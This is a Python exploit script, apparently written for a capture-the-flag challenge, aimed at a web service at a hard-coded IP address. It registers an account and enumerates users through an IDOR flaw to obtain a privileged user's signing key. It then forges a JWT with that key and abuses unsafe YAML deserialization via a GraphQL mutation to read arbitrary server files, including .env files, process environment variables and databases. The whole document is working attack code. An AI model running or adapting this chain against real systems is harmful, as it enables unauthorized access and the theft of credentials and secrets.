#!/usr/bin/env python3
"""Get file read via YamalBio to find OVERCLOCK credentials."""
import requests
import base64
import hashlib
import hmac
import json
import sys

TARGET = "http://54.151.159.120:8000"
s = requests.Session()

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

def b64url_json(data: dict) -> str:
    return b64url(json.dumps(data, separators=(",", ":")).encode())

def forge_jwt(user: dict) -> str:
    header = {"alg": "HS256", "typ": "JWT"}
    payload = {"user_id": user["id"], "name": user["name"], "sign_key": user["sign_key"]}
    signing_input = f"{b64url_json(header)}.{b64url_json(payload)}"
    sig = hmac.new(user["sign_key"].encode(), signing_input.encode(), hashlib.sha256).digest()
    return signing_input + "." + b64url(sig)

def read_file(token: str, filepath: str) -> str:
    """Read a file via YAML deserialization."""
    headers = {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}
    
    yaml = f"flag1: !<tag:yaml.org,2002:python/object/apply:builtins.next> [!<tag:yaml.org,2002:python/object/apply:builtins.open> [\"{filepath}\"]]"
    
    # Submit bio
    r = s.post(f"{TARGET}/graphql", headers=headers,
              json={"query": 'mutation SubmitBio($p: String!) { submitBio(payload: $p) { id status message } }',
                     "variables": {"p": yaml}}, timeout=15)
    r.raise_for_status()
    sub_id = r.json()["data"]["submitBio"]["id"]
    print(f"    [+] Submission {sub_id}")
    
    # Commit
    r = s.post(f"{TARGET}/graphql", headers=headers,
              json={"query": f'mutation {{ commitBio(submissionId: {sub_id}) {{ status message }} }}'}, timeout=15)
    print(f"    [+] Commit: {r.json()}")
    
    # Read result
    r = s.post(f"{TARGET}/graphql", headers=headers,
              json={"query": "{ playerBio { personalInfo } }"}, timeout=15)
    info = r.json().get("data", {}).get("playerBio", {}).get("personalInfo", {})
    return info.get("flag1", "")

# Step 1: Register & login
import secrets
username = "p" + secrets.token_hex(4)
password = "P" + secrets.token_hex(8)

r = s.post(f"{TARGET}/api/signup", json={"name": username, "password": password}, timeout=10)
r.raise_for_status()
uid = r.json()["id"]
print(f"[+] Registered: {username} (id={uid})")

r = s.post(f"{TARGET}/api/login", json={"name": username, "password": password}, timeout=10)
token = r.json()["token"]
print(f"[+] Logged in")

# Step 2: IDOR to find privileged user
headers = {"Authorization": f"Bearer {token}"}
scout = None
for uid in range(1, 20):
    r = s.get(f"{TARGET}/api/users/{uid}", headers=headers, timeout=10)
    if r.status_code != 200:
        break
    u = r.json()
    if u.get("can_edit_yaml_bio"):
        scout = u
        print(f"[+] Found scout: {u['name']} (id={u['id']}, sign_key={u['sign_key'][:16]}...)")
        break

if not scout:
    print("[-] No scout found!")
    sys.exit(1)

# Step 3: Forge JWT
forged = forge_jwt(scout)
print(f"[+] Forged scout JWT")

# Step 4: Read files to find OVERCLOCK credentials
print("\n=== READING OVERCLOCK FILES ===")

files_to_read = [
    "/flag",
    "/flag.txt", 
    "/FLAG",
    "/app/.env",
    "/app/config.yaml",
    "/app/config.yml",
    "/app/config.json",
    "/app/Caddyfile",
    "/etc/hostname",
    "/proc/1/environ",
    "/proc/self/environ",
    "/app/data.db",
    "/app/database.db",
    "/app/overclock.db",
    "/F L A G .md",  # YamalBio flag
]

for f in files_to_read:
    try:
        content = read_file(forged, f)
        if content and content.strip():
            print(f"\n[+] FILE: {f}")
            print(content[:1000])
            if "MPTC{" in content or "flag{" in content:
                print(f"\n*** FLAG FOUND in {f} ***")
    except Exception as e:
        print(f"    [!] Error reading {f}: {e}")

print("\n=== DONE ===")
